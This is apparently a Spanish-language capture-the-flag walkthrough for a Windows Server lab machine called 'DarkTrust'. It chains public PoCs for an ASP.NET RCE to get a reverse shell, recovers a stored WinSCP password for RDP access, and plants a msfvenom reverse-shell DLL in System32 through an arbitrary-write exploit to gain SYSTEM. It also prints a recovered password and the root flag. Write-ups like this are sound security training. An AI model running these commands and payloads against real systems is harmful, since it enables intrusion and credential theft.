# DarkTrust

Dificultad: Media

### Reconocimiento

#### 1. Descubrimiento y puertos expuestos

El objetivo respondió a `ping` con TTL `127`, compatible con un sistema Windows. El escaneo completo encontró únicamente dos puertos TCP abiertos: `443` (HTTPS) y `3389` (RDP).

```bash
ping -c 1 10.129.167.6
sudo nmap -sS -p- --open --min-rate 1000 -n -Pn 10.129.167.6 -oG allPorts
sudo nmap -sVC -p443,3389 10.129.167.6 -oN targeted
```

Nmap identificó `443/tcp` como Microsoft IIS `10.0` con ASP.NET y `3389/tcp` como Microsoft Terminal Services. RDP quedaría como posible vía de acceso si se obtenían credenciales válidas.

#### 2. Fingerprinting del sitio web

```bash
whatweb https://10.129.167.6
```

El sitio respondió `200 OK` y mostró el título **DarkTrust Advisory**, IIS `10.0` y ASP.NET `4.0.30319`. El certificado TLS era autofirmado y tenía `DarkTrust` como nombre común. La búsqueda inicial en SearchSploit no devolvió exploits para IIS `10.0`, así que se continuó investigando la aplicación ASP.NET.

#### 3. Correlación de versiones con vulnerabilidades recientes

La huella inicial mostró IIS `10.0` y ASP.NET `4.0.30319`. Buscando algo de información:

* [**CVE-2026-142748 — NemeSiiS**](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748) **(CVSS 9.8, crítica):** RCE no autenticada en la compilación en tiempo de ejecución de ASP.NET sobre .NET Framework. Microsoft confirmó ataques observados.
* [**CVE-2026-105519 — IIS Path Equivalence RCE**](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-105519) **(CVSS 8.1; impacto crítico según Microsoft):** fallo de equivalencia de rutas en IIS, con explotación detectada y entrada en KEV.
* [**CVE-2026-145705 — iis2bleed**](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-145705) **(CVSS 7.5, importante):** lectura fuera de límites en HTTP.sys, capaz de divulgar memoria de un proceso privilegiado.

Por el RCE directo, la confirmación de ataques y la presencia de ASP.NET, se priorizó comprobar **CVE-2026-142748**. La prueba del PoC que sigue fue la que confirmó la vulnerabilidad en este objetivo.

### Explotación

#### 1. Comprobación de CVE-2026-142748 (NemeSiiS)

Se descargó el PoC de **NemeSiiS** para comprobar la exposición de IIS/ASP.NET:

```bash
wget https://raw.githubusercontent.com/dinosn/CVE-2026-142748/refs/heads/main/poc.py
python3 poc.py --target https://10.129.167.6 --insecure
```

La primera ejecución sin `--insecure` falló porque el certificado era autofirmado. Al ignorar la validación TLS, el PoC probó varias rutas de WinSxS; los `404` indicaban que una ruta candidata no existía. Una de ellas devolvió `200 OK` y el marcador `NEMESIIS-RCE:DARKTRUST`, confirmando la vulnerabilidad.

#### 2. Obtención de una shell como `svc_web`

Se descargó el ejecutor y se abrió una shell interactiva:

```bash
wget https://raw.githubusercontent.com/cleverg0d/NemesIIS-CVE-2026-142748/refs/heads/main/nemesiis_exec.py
python nemesiis_exec.py --target https://10.129.167.6 --shell
```

El PoC confirmó que la ejecución remota se realizaba como `darktrust\svc_web`. Para obtener una conexión inversa, se dejó un listener en el puerto `4444` y se indicó la IP de la interfaz VPN (`10.10.14.65`):

```bash
# En una terminal
nc -lvnp 4444

# En otra terminal
python nemesiis_exec.py --target https://10.129.167.6 --reverse 10.10.14.65:4444
```

El ejecutor informó `HTTP 500` al separar el proceso, pero ese mensaje no significó que la ejecución fallara: el listener recibió la conexión y `whoami` confirmó `darktrust\svc_web`. Desde esta cuenta se inició la enumeración local documentada en **Escalada de privilegios**.

### Escalada de privilegios

#### 1. Reconocimiento inicial de identidad (`whoami /all`)

Al obtener la primera shell web (sin estado / _stateless_) sobre IIS en `c:\Windows\System32\inetsrv`:

```cmd
whoami /all
```

**Interpretación:**

* **Usuario:** `darktrust\svc_web` (cuenta local custom con `RID 1000`, confirmada por `NT AUTHORITY\Local account`).
* **Grupos relevantes:** `BUILTIN\IIS_IUSRS`, `IIS APPPOOL\DefaultAppPool`, `BUILTIN\Users`.
* **Integridad:** `Mandatory Label\Medium Mandatory Level`.
* **Privilegios:** únicamente `SeChangeNotifyPrivilege` (`Enabled`) y `SeIncreaseWorkingSetPrivilege` (`Disabled`).
* **Conclusión:** sin `SeImpersonatePrivilege` ni privilegios de escalada directa a `SYSTEM`, y sin pertenencia a `Administrators`. Se descartan ataques tipo Potato y UAC Bypass; toca enumerar archivos, usuarios y software instalado.

_(Nota operativa: al ser una webshell stateless, `cd` no persiste entre comandos; hay que usar rutas absolutas o encadenar con `&&`, ej. `cd c:\inetpub\wwwroot && dir /a`)._

***

#### 2. Barrido de rutas base y descartes rápidos

* **`C:\inetpub\wwwroot\web.config`:** muestra configuración ASP.NET (`targetFramework="4.0"`, `machineKey`, `default.aspx`), sin credenciales de bases de datos ni de otros usuarios.
* **`C:\inetpub\logs` y `C:\inetpub\history`:** `Access is denied`.
* **`C:\Users\Public\setup.ps1`:** script de aprovisionamiento inicial de HTTPS/IIS de la máquina, sin secretos.
* **`C:\ProgramData\ssh`:** carpeta vacía con permisos `(RX)` para `Authenticated Users`. Descartada.
* **`C:\Program Files (x86)`:** solo directorios estándar de fábrica (`03/31/2024` / `12/09/2026 03:57 AM`). Descartado.

***

#### 3. Enumeración de usuarios y cruce con puertos externos

```cmd
net user
dir /a c:\Users
net user sarah
```

**Hallazgos:**

* Usuarios reales en el equipo: `Administrator`, `david`, `James`, `sarah`, `svc_web` (el resto —`DefaultAccount`, `Guest`, `WDAGUtilityAccount`— es ruido de fábrica).
* En `C:\Users` solo tienen perfil creado `Administrator`, `sarah` y `svc_web`.
* `net user sarah` revela:
  * **`Local Group Memberships: *Remote Desktop Users`**
  * `Password last set: 12/9/2026 7:18:12 AM`
  * `Last logon: 12/9/2026 7:49:50 AM`
* **Cruce con escaneo externo:** el puerto **`3389/tcp` (RDP)** está abierto, por lo que cualquier credencial válida de `sarah` da acceso directo por RDP.

***

#### 4. Hallazgo de credenciales en `C:\Program Files\WinSCP`

Al listar `C:\Program Files` prestando atención a las fechas (`12/09/2026 07:25 AM`, entre la creación de `sarah` y su `Last logon`), destaca la carpeta **`WinSCP`**:

```cmd
dir /a "c:\Program Files"
type "c:\Program Files\WinSCP\WinSCP.ini"
```

Contenido relevante encontrado en `WinSCP.ini`:

```ini
[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53
```

* WinSCP almacena la contraseña de sesión de forma reversible (usando `HostName`, `UserName` y `Password`).
* Contraseña recuperada: `eHZGymcLkQnN7!`
* Dato adicional para notas: referencia al host **`dc.darktrust.htb`**.

***

#### 5. Acceso remoto a `sarah` vía RDP (desde Linux)

Al usar `xfreerdp3` desde Zsh hacia una IP directa:

1. Hay que envolver la contraseña en comillas simples (`'...'`) por el carácter `!` (evitar expansión de historial en Zsh).
2. Hay que desactivar Kerberos con `'/auth-pkg-list:!kerberos'` (también entre comillas simples en Zsh) para evitar el timeout negociando Kerberos frente a IP y forzar NTLM.

```bash
xfreerdp3 /u:sarah /p:'eHZGymcLkQnN7!' /v:10.129.168.229 /cert:ignore /dynamic-resolution +clipboard '/auth-pkg-list:!kerberos'
```

_(La máquina usa Windows Server Core: si aparece el menú `sconfig`, opción `15` para salir a línea de comandos)._

***

#### 6. Enumeración inicial como `sarah`

```powershell
whoami /all
```

**Resultado:** `darktrust\sarah`, miembro de `BUILTIN\Users` y `BUILTIN\Remote Desktop Users`, con integridad `Medium Mandatory Level`. No aparecen `SeImpersonatePrivilege` ni pertenencia a `Administrators`; se descartan Potato y los UAC bypass triviales y se continúa buscando vulnerabilidades del sistema o errores de configuración.

```powershell
dir /s /b C:\Users\sarah
Get-Content "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
cmdkey /list
```

El historial contiene comandos de `PrivescCheck` y descargas, pero no contraseñas en claro. `cmdkey /list` no muestra credenciales guardadas. Los informes de `PrivescCheck` de la fase anterior siguen en `C:\Users\sarah` como referencia.

La revisión de versión, parches, servicios y tarea programada se documenta a continuación. Queda pendiente registrar la enumeración de `david` y `James`, `ipconfig /all` y `netstat -ano` si todavía resulta necesaria.

***

#### 7. Versión y estado de parcheo

```powershell
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
```

```
OS Name:     Microsoft Windows Server 2025 Datacenter
OS Version:  10.0.26100 N/A Build 26100
System Type: x64-based PC
```

```powershell
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion" |
    Select-Object ProductName, DisplayVersion, CurrentBuild, UBR
```

```
ProductName                    DisplayVersion CurrentBuild   UBR
-----------                    -------------- ------------   ---
Windows Server 2025 Datacenter 24H2           26100        33296
```

```powershell
Get-HotFix
```

```
Source        Description      HotFixID      InstalledBy          InstalledOn
------        -----------      --------      -----------          -----------
DARKTRUST     Update           KB5042098                          9/6/2024
DARKTRUST     Security Update  KB5120233     NT AUTHORITY\SYSTEM  12/9/2026
DARKTRUST     Security Update  KB5120232     NT AUTHORITY\SYSTEM  12/9/2026
```

La máquina reporta el build completo `10.0.26100.33296`. Según la identificación de parches realizada durante la sesión, `KB5120233` corresponde a la CU de agosto de 2026 y `KB5120232` al SSU; faltarían las actualizaciones de septiembre a diciembre de 2026. El `BuildString` del informe previo de `PrivescCheck` (`26100.33296...260808-0624`) indica fecha de compilación `2026-08-08`.

***

#### 8. Hipótesis de vulnerabilidad

La búsqueda realizada fue:

> `windows server 2025 vulnerabilities since september 2026 privilege escalation with poc trust`

La hipótesis investigada fue **CVE-2026-81963 — Elevation of Privilege in Windows Update Stack**, descrita en las notas de la sesión como CVSS 7.8 y presente en CISA KEV. El build `26100.33296` sería anterior al umbral indicado, `10.0.26100.33438`. Se identificaron los PoCs públicos TrustedHive (`dis0rder0x00`, escritura arbitraria como SYSTEM) y TrustedDpx (`BarwSirati`, carga lateral de `dpx.dll`). Para este walkthrough se eligió TrustedHive por su primitiva de escritura directa.

***

#### 9. Descarga del PoC

```powershell
curl.exe http://10.10.14.65:8000/x64_TrustedHive_Boring_Console.exe -o C:\Users\sarah\script.exe
Get-Item C:\Users\sarah\script.exe
```

La salida `NativeCommandError` de PowerShell correspondía a la barra de progreso de `curl.exe` en `stderr`; la descarga terminó correctamente. El archivo tenía `154624` bytes (`151 KiB`).

***

#### 10. Prueba de la primitiva de escritura

```powershell
"Prueba de escritura SYSTEM - TrustedHive" |
    Out-File -FilePath C:\Users\sarah\test_input.txt -Encoding ASCII
New-Item -ItemType Directory -Path C:\Users\sarah\TrustedHive_Test -Force
.\script.exe C:\Users\sarah\test_input.txt C:\Users\sarah\TrustedHive_Test\prueba.txt
```

Salida relevante:

```
[3] Object symlinks: COMPONENTS -> hive, COMPONENTS.LOG1 -> target  (no privilege)
  COMPONENTS.LOG1 -> C:\Users\sarah\TrustedHive_Test\prueba.txt
[5] executor.Initialize(ReferenceImage=<img>) -> SYSTEM creates the target file
  (executor returned 0x800706be - expected; the load aborts after LOG1 is created)
[6] SYSTEM created: C:\Users\sarah\TrustedHive_Test\prueba.txt
[7] Writing input file contents into the SYSTEM-created file (medium-IL user)
[+] SUCCESS  ->  C:\Users\sarah\TrustedHive_Test\prueba.txt
[+] Owner: NT AUTHORITY\SYSTEM.
```

La lectura del archivo de prueba confirmó que el contenido se escribió íntegramente y que el propietario era `SYSTEM`. En esta ejecución, `0x800706be` (`RPC_S_CALL_FAILED`) apareció después de crear `COMPONENTS.LOG1` y fue reportado por el PoC como esperado; la escritura se completó.

***

#### 11. Selección de payload y ruta de activación

La primitiva permite crear/escribir archivos con contexto SYSTEM, pero hace falta que un proceso privilegiado cargue el archivo. Se consideraron estas alternativas:

| Opción | Payload         | Ruta / mecanismo                                           |
| ------ | --------------- | ---------------------------------------------------------- |
| A      | `phoneinfo.dll` | `C:\Windows\System32\`; activar la tarea `QueueReporting`  |
| B      | `dpx.dll`       | Sandbox propio y cliente de TrustedDpx (COM CBS)           |
| C      | `.exe`          | Directorio incluido en `PATH` y posterior _path hijacking_ |

Se eligió la opción A. La hipótesis de la sesión fue que `wermgr.exe` intentaría cargar `phoneinfo.dll` desde `System32` y que la tarea `QueueReporting` se ejecutaría como `SYSTEM`.

```powershell
Get-Service WerSvc
schtasks /query /tn "\Microsoft\Windows\Windows Error Reporting\QueueReporting" /v /fo list
```

La sesión reportó `WerSvc` en ejecución y la tarea habilitada, por lo que se continuó probando esta ruta.

***

#### 12. Generación y transferencia de `phoneinfo.dll`

En el equipo de pruebas se generó el payload:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.65 LPORT=4444 -f dll -o phoneinfo.dll
```

El resultado indicado fue `460` bytes de payload y `9216` bytes para el archivo DLL. Se anotó que `phoneinfo.dll` no existía previamente en esa instalación de Server 2025; el tamaño observado correspondía al archivo de prueba generado.

```powershell
curl.exe http://10.10.14.65:8000/phoneinfo.dll -o C:\Users\sarah\phoneinfo.dll
Get-Item C:\Users\sarah\phoneinfo.dll
```

El archivo transferido tenía `9216` bytes, coincidente con el generado.

***

#### 13. Escritura de `phoneinfo.dll` en `System32`

```powershell
.\script.exe .\phoneinfo.dll C:\Windows\System32\phoneinfo.dll
```

Salida relevante:

```
[3] Object symlinks: COMPONENTS -> hive, COMPONENTS.LOG1 -> target  (no privilege)
  COMPONENTS.LOG1 -> C:\Windows\System32\phoneinfo.dll
[5] executor.Initialize(ReferenceImage=<img>) -> SYSTEM creates the target file
[6] SYSTEM created: C:\Windows\System32\phoneinfo.dll
[+] SUCCESS  -> C:\Windows\System32\phoneinfo.dll
[+] 9216 bytes of 'C:\Users\sarah\phoneinfo.dll' written to a location a medium-IL user cannot create in.
[+] Owner: NT AUTHORITY\SYSTEM.
```

La ejecución reportó que el archivo se creó mediante la redirección de `COMPONENTS.LOG1`, con propietario `SYSTEM`, y luego se escribió el contenido de la DLL.

***

#### 14. Activación y comprobación de la shell

En el equipo de pruebas se dejó un listener en el puerto `4444`. Desde la sesión de `sarah` se solicitó ejecutar la tarea:

```powershell
schtasks /run /tn "\Microsoft\Windows\Windows Error Reporting\QueueReporting"
```

La tarea respondió que ya estaba en ejecución y que se había intentado iniciar. A continuación, el listener recibió una conexión desde `10.129.170.0`. En esa shell, `whoami /all` reportó:

```
User Name           SID
=================== ========
nt authority\system S-1-5-18

Mandatory Label\System Mandatory Level   S-1-16-16384
BUILTIN\Administrators                   S-1-5-32-544
...
SeDebugPrivilege        Enabled
SeTcbPrivilege          Enabled
SeImpersonatePrivilege  Enabled
```

La sesión quedó identificada como `NT AUTHORITY\SYSTEM`, con nivel de integridad `System` y privilegios elevados.

Desde la shell obtenida:

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

```
59835892cad77b5e25d00c9379e9fd4d
```
